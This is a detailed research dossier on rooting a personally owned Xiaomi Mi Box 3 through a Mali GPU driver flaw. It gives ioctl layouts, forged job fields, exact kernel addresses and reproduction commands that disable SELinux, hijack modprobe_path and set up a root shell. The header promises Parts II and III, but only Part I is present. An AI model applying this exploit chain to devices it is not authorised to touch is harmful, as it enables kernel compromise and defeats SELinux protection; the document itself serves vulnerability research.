# Technical dossier — Xiaomi Mi Box 3 (MDZ-16-AB, `once`)

> Exhaustive archive of the work on a personally owned Xiaomi Mi Box 3.
> **Part I** (root exploit): target, Mali GPU write primitive, SELinux analysis,
> address discovery, final exploit chain, dead ends, sources, and reproduction — validated
> on a real box in RAM only (no flash writes).
> **Part II** (bootloader exploit): environment-partition `lock` patch from the root
> helper, orange fastboot, full stock dump, shared-DTB trap and signed-OTA rescue,
> maskrom/TPL detour and Android 9 restore.
> **Part III** (disassembly and secure-boot bypass): secure boot analysis, U-Boot reverse
> engineering, the BCB/`bootm` bypass, first 5.15 boots, device-tree partition-table port,
> display clock bug, commit list, log excerpts and open items.

---

## Part I — From a Mali GPU bug to kernel root (RAM-only)

---

## 0. One-page summary

**Goal**: obtain `uid=0` (root) on a Xiaomi Mi Box 3 (Android TV 9, kernel 4.9.113,
Amlogic S905 "gxl" SoC, Mali-450 Utgard GPU), without UART, without flashing, and
without a destructive tool.

**Primitive**: the Mali Utgard driver accepts an "external" GPU *bind* with a
user-supplied physical address and no validation (`MALI_IOC_MEM_BIND` +
`BIND_EXTERNAL`). We can therefore map any physical page of the kernel into the
GPU address space, then modify it with the pixel processor's write-back (WB) unit
via a forged PP job. Initially: 128 bytes per job (16 copies of an 8-byte block).
Key discovery: the `WB Target Flags` register (job offset 192) bit 1 (`0x02`)
reduces the write to **exactly 8 bytes**, which makes targeted writes safe (no
more overflow).

**Blocker**: `modprobe_path` alone is not enough. The SELinux `kernel` domain (sid 1)
of the `call_usermodehelper` helper cannot execute any file (`neverallow kernel
*:file { entrypoint execute_no_trans }` in the AOSP P policy). SELinux must be
neutralized.

**Approaches studied**:
- `ss_initialized = 0`: `security_compute_av()` returns "everything allowed" for
  *new* decisions, but denials already in the AVC cache keep blocking (and the
  cache line contains `policy_rwlock`, written constantly → cache-coherence race).
- `selinux_enforcing = 0`: `avc_denied()` then grants **even cached denials**.
  This is the retained target.
- `security_hook_heads` (`.data`): empty a hook list (next=prev=&head) and the
  hook is disabled for all LSMs. Used to obtain `uid=0` via `setuid(0)` (hooks
  `capable` + `task_fix_setuid` emptied) and to write the sysctls (hooks
  `inode_permission`, `file_permission`, `file_open` emptied).

**Address discovery**: the box kernel differs from our MiCode build. `.data` is
shifted by `+0x30000` (confirmed empirically), but the internal `.bss` shift is
`+0x10c0` (unknown at first → failures). Once `uid=0` is obtained, we write
`kptr_restrict=0` and read `/proc/kallsyms`: **all exact addresses** are recovered.
The box `.bss` is indeed `+0x10c0` relative to ours.

**Final chain** (fits in one command):
1. write `selinux_enforcing = 0` (phys `0x2ada728`) via the GPU;
2. write `modprobe_path = "/data/local/tmp/x"` (phys `0x2869df0`);
3. trigger `request_module()` (`socket(AF_INET, SOCK_STREAM, 132)`);
4. the kernel executes `/data/local/tmp/x` with init credentials: **`uid=0`, `u:r:kernel:s0`**.

**Final tools**: `mibox-pwn` (one command) then `mibox-r 'command'` and
`mibox-shell` (interactive root shell).

---

## 1. Target

| Item | Value |
|---|---|
| Model | Xiaomi Mi Box 3, MDZ-16-AB, codename `once` |
| SoC | Amlogic S905 (family `gxl`), 4× Cortex-A53, Mali-450 MP3 (Utgard) |
| Android | Android TV 9, build `PI 3934` (2021-09-28) |
| Kernel | Linux 4.9.113, `#1 SMP PREEMPT Tue Sep 28 18:17:00 CST 2021` |
| User space | 32-bit (armv8l), arm64 kernel |
| ADB | USB, serial `13878580326574` |
| Security | SELinux enforcing, dm-verity, locked bootloader |
| Config | `/tmp/opencode/box_config_exact` (extracted from `/proc/config.gz`) |

### 1.1 Reference kernel

- Source: `MiCode/MiTV_OpenSource`, branch `dangal-p-oss`, single commit
  `2ecab23dd kernel:oss: push the kernel package of dangal-p-oss`.
- Local build: Linaro GCC 6.3.1 2017.02 (`/home/onelots/toolchain/...`), `vmlinux` +
  `System.map` produced in `/home/onelots/aml-src/dangal/`.
- Local fixes needed to compile:
  - `security/selinux/selinuxfs.c`: remove the two `[SEL_ENFORCE_NO_CRED_CHK]`
    lines (the symbol `sel_enforce_no_cred_chk_ops` does not exist in the OSS drop);
  - `drivers/leds/led-class.c`: remove `&led_gpio_group,`;
  - `CONFIG_AMLOGIC_VIDEOSYNC=y`;
  - `cross_compile_tool/libexec/gcc/aarch64-linux-gnu/6.3.1/liblto_plugin.so` → symlink;
  - `HOSTCC='gcc -fcommon'` for `scripts/dtc` (host gcc 14).

### 1.2 Differences between the local build and the box

Config: only 10 differences, all in `drivers/`/`sound/` (VIDEOSYNC, XM_UTILS,
BUTTONSLIGHT, DEBUG_FTRACE_PSTORE…). The box source contains vendor patches that
are absent from the OSS drop (e.g. `AMLOGIC_DEBUG_FTRACE_PSTORE`), which explains
the internal shifts.

---

## 2. Constraints

- No UART, no flashing, no destructive tool.
- A failure can crash/reboot the box (watchdog, `panic_timeout=1`) but must never
  brick it: RAM writes only.
- The box reboots itself every day around 04:00 (Cast "daily reboot" service) →
  root is ephemeral.
- `adb` over USB; several devices are connected to the host machine → always use
  `-s 13878580326574`.

---

## 3. Exploit overview

```
┌──────────────┐   ioctl /dev/mali   ┌─────────────────────────────┐
│ user space   │────────────────────▶│ Mali Utgard driver (kernel) │
│ (pp_poke)    │                     └──────────────┬──────────────┘
│              │   forged PP job                    │ external bind
│              │────────────────────▶┌──────────────▼──────────────┐
│              │                     │ Mali-450 GPU: PP + WB        │
│              │                     │ writes 8 bytes to phys RAM   │
└──────────────┘                     └──────────────┬──────────────┘
                                                    │
                     ┌──────────────────────────────▼─────────────────────────────┐
                     │ Kernel RAM: selinux_enforcing = 0, modprobe_path = …       │
                     └──────────────────────────────┬─────────────────────────────┘
                                                    │ request_module()
                     ┌──────────────────────────────▼─────────────────────────────┐
                     │ call_usermodehelper → /data/local/tmp/x (uid 0, kernel sid) │
                     └────────────────────────────────────────────────────────────┘
```

---

## 4. The Mali GPU primitive

### 4.1 Hardware context

- Mali-450 MP3 (Utgard), GP (geometry) and PP (pixel) units.
- The PP has a *write-back* (WB) unit that writes the tile buffer to memory.
- The driver is the ARM Utgard driver (r7p0/r8p0), with Amlogic extensions (ION,
  DMA-BUF, fences).

### 4.2 ION / DMA-BUF and command buffers

- `/dev/ion`, Amlogic heaps: `vmalloc_ion` (id 0), `cma_ion` (id 4), `codec_ion` (id 5).
- ioctls:
  - `ION_IOC_ALLOC = 0xc0204900` (32-byte struct)
  - `ION_IOC_SHARE = 0xc0084904`
  - `ION_IOC_CUSTOM = 0xc0104906`, cmd 8 = `ION_IOC_MESON_PHYS_ADDR` (phys + size)
- The command buffer is allocated in `vmalloc_ion`, CPU-mapped, flushed, then bound
  into the GPU via `MALI_IOC_MEM_BIND` with `BIND_DMA_BUF` (bit 9) at
  `CMD_VA = 0x20000000`.

### 4.3 The external bind (the bug)

`MALI_IOC_MEM_BIND = 0xc0288302` takes a structure:

```c
struct mali_bind {
    uint64_t ctx;
    uint32_t vaddr, size, flags, padding;
    uint32_t word0, rights, ext_flags, pad2;
};
```

With `flags = BIND_EXTERNAL (1 << 11)`, `word0` is an **arbitrary physical
address**. The driver creates a GPU PTE directly to that page, without checking
that it belongs to the user. This is the core of the primitive: any physical page
of the kernel becomes readable/writable by the GPU.

Observed constraint: **one effective external bind per Mali session** (a second
bind in the same process overwrites/ignores the first). Hence the split into
separate processes.

### 4.4 Forged PP job

The job is a 408-byte structure passed to `MALI_IOC_PP_START_JOB` (0xc1988400).
The useful fields (byte offsets):

| offset | field | value used |
|---|---|---|
| 8 | user_job_ptr | 0x7777 |
| 20 | frame[0] / PLBU cmd list | `CMD_VA` |
| 24 | frame[1] / render (RSW) | `CMD_VA + 0x1000` |
| 28 | frame[2] / vertex | 0 |
| 32 | frame[3] / flags | 0x02 |
| 44,48 | frame[6],[7] / clear color | `col0`, `col1` |
| 52,56 | frame[8],[9] / clear color 2 | `col0`, `col1` |
| 68 | frame[12] / fragment stack | `CMD_VA + 0x2000` |
| 72 | frame[13] / stack size/ptr | `(0x400 << 16) | 0x400` |
| 84,88 | frame[16],[17] / origin | 1, 1 |
| 92 | frame[18] / subpixel | 0x77 |
| 96 | frame[19] / tiebreak | 1 |
| 104 | frame[21] / scale | 0xE0C |
| 108 | frame[22] / layout | 0x8888 |
| 168 | WB0 source select | 0x02 |
| 172 | WB0 target address | target GPU address |
| 176 | WB0 pixel format | 0x06 |
| 180 | WB0 AA format | 0 |
| 184 | WB0 layout | 0 |
| 188 | WB0 scanline | 0 |
| **192** | **WB0 target flags** | **0 or 0x02** |
| 196 | WB0 MRT enable | 0 |
| 200 | WB0 MRT offset | 0 |
| 328 | num_cores | 1 |
| 352 | flags | 0 |
| 396 | fence | -1 |
| 400 | timeline_point_ptr | &done (user space) |

Command list (shader) written at `CMD_VA`:

```c
c[0] = 0;
c[1] = 0xB8000000;
c[2] = 0xE0000002 | (((CMD_VA + 0x3000) >> 3) & ~0xE0000003);
c[3] = 0xB0000000;
c[4] = 0;
c[5] = 0xBC000000;
c[6] = 0;
c[7] = 0;
```

### 4.5 128-byte write and permutation

By default, the WB writes **128 bytes = 16 copies of the 8-byte block** supplied
in the clear color, with the measured permutation:

```
out[i] = in[perm[i]]        perm = {4,5,2,3,0,1,6,7}
```

To write a desired block `w[8]`, pre-permute it: `in[perm[i]] = w[i]`.

Measurement: 8-byte period, 16 repetitions, exact address (validated in a private
ION page, `cat /proc/version`, `/proc/sys/net/ipv4/ip_forward`, `avc/cache_threshold`…).

### 4.6 Discovering the 8-byte mode

By sweeping the job parameters on a private ION page (`pp_read shape`), we observe
that the **WB Target Flags** register changes the extent:

| `job[192]` | effect |
|---|---|
| 0x00 | 128 bytes (16×8) |
| 0x01 | no write |
| **0x02** | **exactly 8 bytes** (same permutation) |
| 0x03 | no write |
| 0x04 | 128 bytes, different permutation |
| 0x08 | 128 bytes, different permutation |
| 0x20 | 128 bytes, value not permuted (`deadbeeffeedface`) |

The 8-byte mode requires an 8-byte-aligned address (a 4-byte-aligned address is
rounded down). This mode is what makes the exploit **safe**: no more 120-byte
overflow.

### 4.7 The `pp_poke` tool

Modes:
- `pp_poke <phys-hex> <string>`: write a string in 8-byte blocks (historical 128-byte mode);
- `pp_poke --wb8 <phys> <16 hex>`: exact 8-byte write;
- `pp_poke --wb8seq <phys>:<hex> ...`: several 8-byte writes in the same page;
- `pp_poke --zero <phys> [--probe] [--tries N]`: zero 8 bytes + readback (attr);
- `pp_poke --sweep`: evict all CPU caches, then read `enforce`/`attr`;
- `pp_poke --selftest`, `--wb8test`: calibration in a private ION page;
- `pp_poke --pwn`: write `selinux_enforcing=0`, then re-exec (`--pwnmod`) for
  `modprobe_path` + trigger, with retry/readback;
- `pp_poke --trigger`: `socket(AF_INET, SOCK_STREAM, 132)` + a file with the
  `\x7fELF` format.

Coherence details: the GPU writes to memory without invalidating CPU caches. CPU
reads can therefore see a stale clean copy. Hence `cache_thrash()` (8 MB) and
`coherence_sweep()` (4 pinned threads, 2 MB × 4 passes) before/after writes, plus
readback loops (`enforce` read until it returns `0`).

---

## 5. SELinux

### 5.1 Why `modprobe_path` alone is insufficient

`call_modprobe()` executes `modprobe_path` via `call_usermodehelper`. The kernel
thread has init credentials (`uid 0`, sid `SECINITSID_KERNEL = 1`). The AOSP P
policy contains:

```
neverallow kernel *:file { entrypoint execute_no_trans };
```

→ the `kernel` domain cannot execute **any** file. The helper fails even if
`modprobe_path` is correct. SELinux must therefore be put in permissive mode (or
the hooks bypassed).

### 5.2 The `ss_initialized = 0` idea

`security_compute_av()`:

```c
if (!ss_initialized) { avd->allowed = 0xffffffff; ... return; }
```

and `security_compute_sid()` returns `ssid` for `SECCLASS_PROCESS`. Consequences:
new decisions are all allowed. **But** decisions already present in the AVC cache
(including the `module_request` denial caused by our tests) remain enforced:
`avc_has_perm()` consults the cache before the policy. Moreover, `ss_initialized`
shares its 64-byte cache line with `policy_rwlock`, which is written constantly
(`xadd` in `read_lock`) → the GPU write is overwritten by write-backs. Abandoned
in favor of `selinux_enforcing`.

### 5.3 `selinux_enforcing = 0`

`avc_denied()`:

```c
if (selinux_enforcing && !(avd->flags & AVD_FLAGS_PERMISSIVE))
    return -EACCES;
avc_update_node(AVC_CALLBACK_GRANT, ...);
return 0;
```

So `selinux_enforcing = 0` grants **even cached denials**. This is the ideal
target. The cache line contains `selinux_secmark_refcount` (rarely written) and the
`file_security_cache`/`sel_inode_cache` pointers (read-only) → clean line, the
8-byte write holds (after cache eviction). An 8-byte block at `0x...a728` zeroes
`selinux_secmark_refcount` (initially 0, harmless) and `selinux_enforcing`.

### 5.4 `security_hook_heads`

`struct security_hook_heads` (`.data`, 197 members × 16 bytes = `0xC50`) contains
one `struct list_head` per LSM hook. `call_int_hook()` iterates the list. To disable
a hook, write `next = prev = &head` (empty list) — two 8-byte writes.

Offsets verified by a test kernel module with `_Static_assert` (box config):

| hook | offset |
|---|---|
| capable | 0x080 |
| bprm_set_creds | 0x0e0 |
| bprm_check_security | 0x0f0 |
| bprm_secureexec | 0x100 |
| bprm_committing_creds | 0x110 |
| bprm_committed_creds | 0x120 |
| inode_permission | 0x3a0 |
| file_permission | 0x4a0 |
| mmap_file | 0x4f0 |
| file_mprotect | 0x500 |
| file_open | 0x560 |
| kernel_read_file | 0x600 |
| kernel_module_request | 0x610 |
| task_fix_setuid | 0x620 |

Uses:
- empty `capable` + `task_fix_setuid` → `setuid(0)` succeeds (uid 0, without
  effective caps);
- empty `inode_permission` + `file_permission` + `file_open` → write the sysctls as
  root (`/proc/sys/kernel/modprobe`, `/proc/sys/kernel/core_pattern`,
  `kptr_restrict`…);
- empty `kernel_read_file` → `init_module`/`finit_module` pass the SELinux
  `module_load` check (but we ultimately did not need to load a module);
- empty `bprm_*` → the kernel helper's `exec` is allowed (and domain transitions
  are globally disabled — visible side effect: adb shells stay in `u:r:adbd:s0`).

Limits:
- `sel_write_enforce()` is **not** a hook: it calls
  `task_has_security(current, SECURITY__SETENFORCE)` directly (AVC) → denied while
  enforcing=1. Impossible to go permissive via `/sys/fs/selinux/enforce` without
  writing the variable.
- `init_module` goes through `security_kernel_read_file(NULL, READING_MODULE)` in
  `load_module()` (hook `kernel_read_file`) → it must be emptied to load a module.
- `finit_module` goes through the hook with the file → `module_load` permission
  denied.

---

## 6. Finding the addresses

### 6.1 Section map (box boot log)

```
.text   0xffffff8009080000 - 0xffffff8009de0000   (0xd60000)
.rodata 0xffffff8009de0000 - 0xffffff800a340000   (0x560000)
.init   0xffffff800a340000 - 0xffffff800a840000   (0x500000)
.data   0xffffff800a840000 - 0xffffff800aa01200   (0x1c1200)
.bss    0xffffff800aa01200 - 0xffffff800ab7c664   (0x17b464)
```

Our build (config.mine):

```
.text   0xffffff8009080000 - 0xffffff8009dc0000   (0xd40000)
.rodata 0xffffff8009dc0000 - ...
_sdata  0xffffff800a810000
__bss_start 0xffffff800a9d1200
__bss_stop  0xffffff800ab4d024
```

Global shift: box `.data`/`.bss` = ours + `0x30000` (validated with `init_uts_ns`,
with `linux_proc_banner` in `.rodata` at `+0x20000`, and with `avc_cache_threshold`).
**But** the box's internal `.bss` is actually **+0x10c0** relative to ours
(discovered via kallsyms) — the first attempts on `ss_initialized`/`selinux_enforcing`
therefore failed by `0x10c0`.

VA → phys conversion: `phys = VA - 0xffffff8008000000`
(`_text` phys `0x01080000`).

### 6.2 Empirical oracles

With no memory read at first, addresses were validated by observable effects:

| target | oracle | result |
|---|---|---|
| `init_uts_ns.name.sysname` (`.data`) | `uname -s` | `Linux` → `LinuPWN3` |
| `linux_proc_banner` (`.rodata`) | `cat /proc/version` | `PWNED Linuxon …` |
| `avc_cache_threshold` (`.data`, security) | `/sys/fs/selinux/avc/cache_threshold` | 512 → 4321 → 512 |
| `ipv4_devconf.data[0]` (late `.data`) | `/proc/sys/net/ipv4/ip_forward` | failure → `drivers/sound` shift |
| `selinux_enforcing` (`.bss`) | `/sys/fs/selinux/enforce` | failure (wrong offset), then OK with `+0x10c0` |

### 6.3 kallsyms

Once `uid=0` is obtained (hooks `capable`+`task_fix_setuid` emptied), we write
`/proc/sys/kernel/kptr_restrict = 0` (sysctl accessible as root, file hooks
emptied), then read `/proc/kallsyms`: **150,609 symbols**, full addresses.

Key addresses (box, stable, no effective KASLR):

| symbol | address | phys |
|---|---|---|
| `selinux_enforcing` | `0xffffff800aada72c` | `0x2ada72c` (block `0x2ada728`) |
| `ss_initialized` | `0xffffff800aadddc4` | `0x2adddc4` |
| `selinux_status_page` | `0xffffff800aadde20` | — |
| `security_hook_heads` | `0xffffff800a8b2958` | `0x28b2958` |
| `avc_cache_threshold` | `0xffffff800a8b3608` | `0x28b3608` |
| `modprobe_path` | `0xffffff800a869df0` | `0x2869df0` |
| `core_pattern` | `0xffffff800a8a36e8` | `0x28a36e8` |
| `init_uts_ns` | `0xffffff800a8586b8` | `0x28586b8` |

Full archive: `/tmp/opencode/kallsyms_box.txt`.

### 6.4 What failed before kallsyms

- `--zero 0x2adcd00` (128 B) on `ss_initialized`: wrong offset (needed `+0x10c0`),
  and cache race with `policy_rwlock`.
- `--wb8 0x2ad9668` on `selinux_enforcing`: wrong offset (the right one is `0x2ada728`).
- `--wb8 0x29c14c8` on `ipv4_devconf`: `.data` shift due to `drivers/sound` differences.
- `120` attempts, sweeps, permutations: no effect as long as the address was wrong.

---

## 7. Final chain

### 7.1 Preparation (once per boot)

1. `selinux_enforcing = 0`: `pp_poke --wb8 2ada728 0000000000000000`
   (verification loop: read `/sys/fs/selinux/enforce` until `0`).
2. `modprobe_path = "/data/local/tmp/x"`:
   ```
   pp_poke --wb8seq 2869df0:2f646174612f6c6f \
                    2869df8:63616c2f746d702f \
                    2869e00:7800000000000000
   ```
3. `pp_poke --trigger`: `socket(AF_INET, SOCK_STREAM, 132)` → `request_module()` →
   `call_modprobe()` → `/data/local/tmp/x` (uid 0, `u:r:kernel:s0`).

`pp_poke --pwn` performs 1 + 2 + 3 with self-verification and retry (the process
re-execs itself via `/proc/self/exe --pwnmod` because there is only one external
bind per Mali session).

### 7.2 Helper `x`

Static aarch64 binary:
- writes `/data/local/tmp/pwned` (`uid`, `gid`, context, pid);
- `chmod 666`;
- if `/data/local/tmp/cmd` exists: executes its contents via
  `/system/bin/sh -c` with stdout/stderr to `/data/local/tmp/out`.

### 7.3 Interactive root shell (`rootshell` + `mibox-shell`)

A `rootshell` daemon (static aarch64) is started once via the helper:

```
/data/local/tmp/rootshell >/dev/null 2>&1 &
```

- It listens on the **abstract Unix socket** `\0miboxroot` (no network port open
  on the box; the abstract namespace is not visible in the filesystem).
- It checks `SO_PEERCRED`: only `uid 0` (adbd) and `uid 2000` (adb shell) are
  accepted — an application cannot connect.
- Each connection gets a **pty** (`forkpty`) and runs `/system/bin/sh -i`: line
  editing, history, Ctrl-C, Ctrl-Z, job control.
- On the PC side: `adb forward tcp:12347 localabstract:miboxroot` then
  `nc 127.0.0.1 12347` with the terminal in raw mode.

`mibox-shell` script: arms the exploit if needed, starts the daemon (idempotent:
the bind fails silently if it is already running), creates the forward, puts the
terminal in raw mode, and runs `nc`. Result: an interactive root shell like SSH.

### 7.4 Runner `r`

Device wrapper: writes the command to `cmd`, deletes `out`, triggers the module
request, polls `out`, and prints it. `--stdin` reads the command from stdin
(multi-line, pipes, quotes without problems). The `socket()` blocks until the
helper finishes (`request_module` waits for the process).

### 7.5 On the PC side

```
mibox-pwn                 # arm the root (one command, self-verified)
mibox-r 'id'              # run a command as root
mibox-r 'cmd | pipe'      # pipes OK
printf 'id\nuname -a\n' | mibox-r
mibox-shell               # interactive root shell (pty, Ctrl-C/Ctrl-Z)
```

Scripts: `~/.local/bin/mibox-pwn`, `~/.local/bin/mibox-r`, `~/.local/bin/mibox-shell`.
Device binaries: `/data/local/tmp/{pp_poke,x,r,rootshell}`.

---

## 8. Timeline / dead ends

1. **Recon**: exact config, mitigations (PAN/UAO, DEBUG_RODATA, HARDENED_USERCOPY,
   RANDOMIZE_BASE, KALLSYMS_ALL, MODVERSIONS, DMESG_RESTRICT, PANIC_TIMEOUT=1).
2. **CVE-2019-2215** (binder UAF): `POLLFREE` already patched → abandoned.
3. **CVE-2021-39698**, **CVE-2021-22555**: unavailable/patched → abandoned.
4. **Classic vectors**: SYSVIPC, userfaultfd, overlayfs, BPF-JIT, ret2usr, physmap
   execution, `.text` patching (unreliable runtime addresses) → abandoned.
5. **Mali GPU**: external bind → PP write-back validated (128 B), then 8-byte mode.
6. **SELinux**: `modprobe_path` blocked (`neverallow` kernel exec); `ss_initialized`
   (AVC cache + coherence); `selinux_enforcing` (retained).
7. **Addresses**: MiCode build, section map, oracles, kallsyms.
8. **uid 0** via `security_hook_heads` (`capable` + `task_fix_setuid`).
9. **kptr_restrict=0** → full kallsyms → exact addresses.
10. **Root**: `selinux_enforcing=0` + `modprobe_path` + `request_module` → kernel
    helper uid 0.

### Additional dead ends

- `core_pattern` + child crash: core dump OK (WCOREDUMP), helper not triggered
  because the file/`bprm` hooks were not all emptied at the right moment.
- `uevent_helper` + uhid: viable path but not necessary.
- `sel_write_enforce`: denied by `task_has_security(SECURITY__SETENFORCE)`.
- Module loading: `init_module`/`finit_module` blocked by `module_load`
  (`kernel_read_file`), signature disabled but CRC/vermagic uncertain.
- `ss_initialized`: cached AVC denials are not bypassed.

---

## 9. State / results

- Root obtained: `uid=0`, `u:r:kernel:s0`, execution of arbitrary commands.
- SELinux permissive (`enforce=0`) until the box reboots.
- No flash writes; files created only in `/data/local/tmp`.
- The Cast "daily reboot" (~04:00) restores the original state; rerun `mibox-pwn`.
- The box is currently armed (at the time of archiving).

---

## 10. Step-by-step reproduction

```sh
# 0) prerequisites: adb, binaries pushed
adb -s 13878580326574 push pp_poke /data/local/tmp/pp_poke
adb -s 13878580326574 push x       /data/local/tmp/x
adb -s 13878580326574 push r       /data/local/tmp/r
adb -s 13878580326574 shell 'chmod 755 /data/local/tmp/pp_poke /data/local/tmp/x /data/local/tmp/r'

# 1) arm
adb -s 13878580326574 shell /data/local/tmp/pp_poke --pwn

# 2) root
adb -s 13878580326574 shell /data/local/tmp/r --stdin <<< 'id'
# uid=0(root) ... context=u:r:kernel:s0

# 3) checks
adb -s 13878580326574 shell '/data/local/tmp/r --stdin' <<< 'cat /proc/sys/kernel/modprobe; cat /sys/fs/selinux/enforce'
# /data/local/tmp/x
# 0
```

After a reboot: redo step 1 (the binaries persist in `/data/local/tmp`).

---

## 11. Lessons

- A "brutal" write primitive (128 B) can become surgical by understanding the DMA
  unit's registers (here `WB Target Flags` bit 1 → 8 B).
- CPU/GPU caches are not coherent: always evict before/after and *read back*.
- Vendor kernel addresses differ from an OSS build: the best source remains
  `kallsyms` (via `kptr_restrict=0`) or a memory read.
- SELinux has several layers: LSM hooks (removable), AVC cache (bypassed by
  `enforcing=0`), direct checks (`task_has_security`, `cap_capable`, `neverallow`).
- A `setuid(0)` without effective caps is enough for DAC and for hooked
  `capable()`, but not for a direct `cap_capable` (`has_capability`).
- Always plan for failure: the box reboots cleanly, nothing is written to flash.

---

## 12. Sources

### Kernel / Android / vendor

- MiCode MiTV OpenSource (kernel `dangal-p-oss`):
  https://github.com/MiCode/MiTV_OpenSource
- Linux stable 4.9.113:
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/?h=v4.9.113
- AOSP SELinux policy (android-9.0.0_r36):
  https://android.googlesource.com/platform/system/sepolicy/+/android-9.0.0_r36
- Android SELinux:
  https://source.android.com/docs/security/features/selinux
- Linux LSM:
  https://www.kernel.org/doc/html/latest/security/lsm.html
- `include/linux/lsm_hooks.h` (`struct security_hook_heads`):
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/include/linux/lsm_hooks.h?h=v4.9.113
- SELinux AVC:
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/security/selinux/avc.c?h=v4.9.113
- SELinux services (`ss_initialized`, `security_compute_av`):
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/security/selinux/ss/services.c?h=v4.9.113
- Usermode helper (`modprobe_path`, `call_modprobe`):
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/kernel/kmod.c?h=v4.9.113
- Module loading (`init_module`, `finit_module`, CRCs):
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/kernel/module.c?h=v4.9.113
- Coredump (`core_pattern`):
  https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/fs/coredump.c?h=v4.9.113
- `modprobe` sysctl:
  https://www.kernel.org/doc/html/latest/admin-guide/sysctl/kernel.html#modprobe
- DMA-API / coherence:
  https://www.kernel.org/doc/html/latest/core-api/dma-api-howto.html
- ARM64 KASLR:
  https://www.kernel.org/doc/html/latest/arch/arm64/kaslr.html
- Linaro 6.3.1 2017.02 toolchain:
  https://releases.linaro.org/components/toolchain/binaries/6.3-2017.02/aarch64-linux-gnu/

### GPU Mali / Utgard

- Prior art / original public technique (`RIPMaliUtgard`, author Luke / lr-m):
  https://github.com/lr-m/RIPMaliUtgard
  - https://github.com/lr-m/RIPMaliUtgard/commit/4dec3d8783c30864a4fdc8ad1620598236bce8c4
  - https://github.com/lr-m/RIPMaliUtgard/commit/1f55bfae18d730ba3de032392a6d9e190ff01455
- Amlogic Utgard MiTV4 port used as reference (MIT license, Yeuoly):
  https://github.com/Yeuoly/mitv4-utgard-lpe (commit 41b84f7)
- Amlogic `mali-driver` source showing the compiled-out `mali_mem_validation_check`:
  https://android.googlesource.com/kernel/amlogic-tv-modules/mali-driver/+/7c6e2c22d0cb0e39e969e39bdc0398a2c2f205d9
  https://android.googlesource.com/kernel/amlogic-tv-modules/mali-driver/+/refs/tags/android-tv-10.0.0_r0.1/utgard/r6p2/common/mali_mem_validation.c
- Independent Utgard import that retains the validation check (`superna9999`):
  https://github.com/superna9999/meson_gx_mali_450/blob/391322531863c8b6c719ba7f3e832afb9999ccd3/driver/src/devicedrv/mali/common/mali_mem_validation.c
- ARM Mali Utgard driver (r7p0/r8p0), public archives (e.g. Rockchip/Khadas mirrors):
  https://github.com/rockchip-linux/kernel
- Mali-200/450 registers:
  `drivers/gpu/arm/utgard/r7p0/regs/mali_200_regs.h` (local copy:
  `/tmp/opencode/mali-driver/utgard/r8p0/regs/mali_200_regs.h`)
- Lima (Mali-4xx reverse engineering, PP register documentation):
  https://gitlab.freedesktop.org/lima/linux
  https://gitlab.freedesktop.org/lima/mesa
- ARM Mali-450 (Utgard) — architecture and TRM (DDI 0415A):
  https://developer.arm.com/documentation/ddi0415/a/
- Android ION:
  https://lwn.net/Articles/565469/
- DMA-BUF:
  https://www.kernel.org/doc/html/latest/driver-api/dma-buf.html

### Exploitation techniques / references

- `modprobe_path` (classic technique):
  https://lkmidas.github.io/posts/20210123-linux-kernel-pwn-part-1/
  https://sam4k.com/like-techniques-modprobe_path/
- CVE-2019-2215 (binder UAF, Project Zero):
  https://googleprojectzero.blogspot.com/2019/11/bad-binder-android-in-wild-exploit.html
  https://nvd.nist.gov/vuln/detail/CVE-2019-2215
- CVE-2021-22555 (netfilter):
  https://google.github.io/security-research/pocs/linux/cve-2021-22555/writeup.html
  https://nvd.nist.gov/vuln/detail/CVE-2021-22555
- CVE-2021-39698:
  https://nvd.nist.gov/vuln/detail/CVE-2021-39698
- `kptr_restrict` / `kallsyms`:
  https://www.kernel.org/doc/html/latest/admin-guide/sysctl/kernel.html#kptr-restrict
- Hugo:
  https://gohugo.io/
  https://gohugo.io/content-management/page-bundles/
- Mermaid:
  https://mermaid.js.org/

---

## Appendix A — Exact addresses (box kallsyms)

See `/tmp/opencode/kallsyms_box.txt`. Extracts:

```
ffffff800a8586b8 D init_uts_ns
ffffff800a869df0 D modprobe_path
ffffff800a8a36e8 D core_pattern
ffffff800a8b2958 D security_hook_heads
ffffff800a8b3608 D avc_cache_threshold
ffffff800a8b75d0 D selinux_enabled
ffffff800aada72c B selinux_enforcing
ffffff800aada748 B selinux_checkreqprot
ffffff800aadddc4 B ss_initialized
ffffff800aadde20 b selinux_status_page
```

## Appendix B — Hook offsets (compiled and verified)

```
capable                 0x080
bprm_set_creds          0x0e0
bprm_check_security     0x0f0
bprm_secureexec         0x100
bprm_committing_creds   0x110
bprm_committed_creds    0x120
inode_permission        0x3a0
file_permission         0x4a0
mmap_file               0x4f0
file_mprotect           0x500
file_open               0x560
kernel_read_file        0x600
kernel_module_request   0x610
task_fix_setuid         0x620
sizeof                  0xC50 (197 members)
```

## Appendix C — Files

- `/home/onelots/mibox3-root/exploit/pp_poke.c`: GPU primitive + modes.
- `/home/onelots/mibox3-root/exploit/x.c`: root helper (writes `pwned`, runs `cmd`).
- `/home/onelots/mibox3-root/exploit/r.c`: root command runner.
- `/home/onelots/mibox3-root/exploit/rootshell.c`: interactive shell daemon (abstract socket + pty).
- `/home/onelots/mibox3-root/exploit/rootme.c`: setuid(0) + sysctl writes + trigger.
- `/home/onelots/mibox3-root/exploit/setcore.c`: `core_pattern` + child crash.
- `/home/onelots/mibox3-root/exploit/insmodder.c`: `init_module`/`finit_module`.
- `/home/onelots/mibox3-root/exploit/peek2.c`: `kptr_restrict=0` + kallsyms.
- `/home/onelots/mibox3-root/exploit/pp_read.c`: PP register exploration.
- `/home/onelots/mibox3-root/exploit/gpu_cal.c`, `pp_ex.c`: calibration.
- `/tmp/opencode/kallsyms_box.txt`: box symbol table.
- `/tmp/opencode/box_config_exact`: exact config.
- `/tmp/opencode/klog/boot2.txt`: boot log with the section map.

## Appendix D — Exploitation journal (extracts)

- `attach: 13878580326574 … once`
- `pp_poke --wb8 28586c0 50574e3300000000` → `uname -s`: `LinuPWN3`
- `pp_poke --wb8 1de0010 50574e4544202573` → `/proc/version`: `PWNED Linuxon 4.9.113 …`
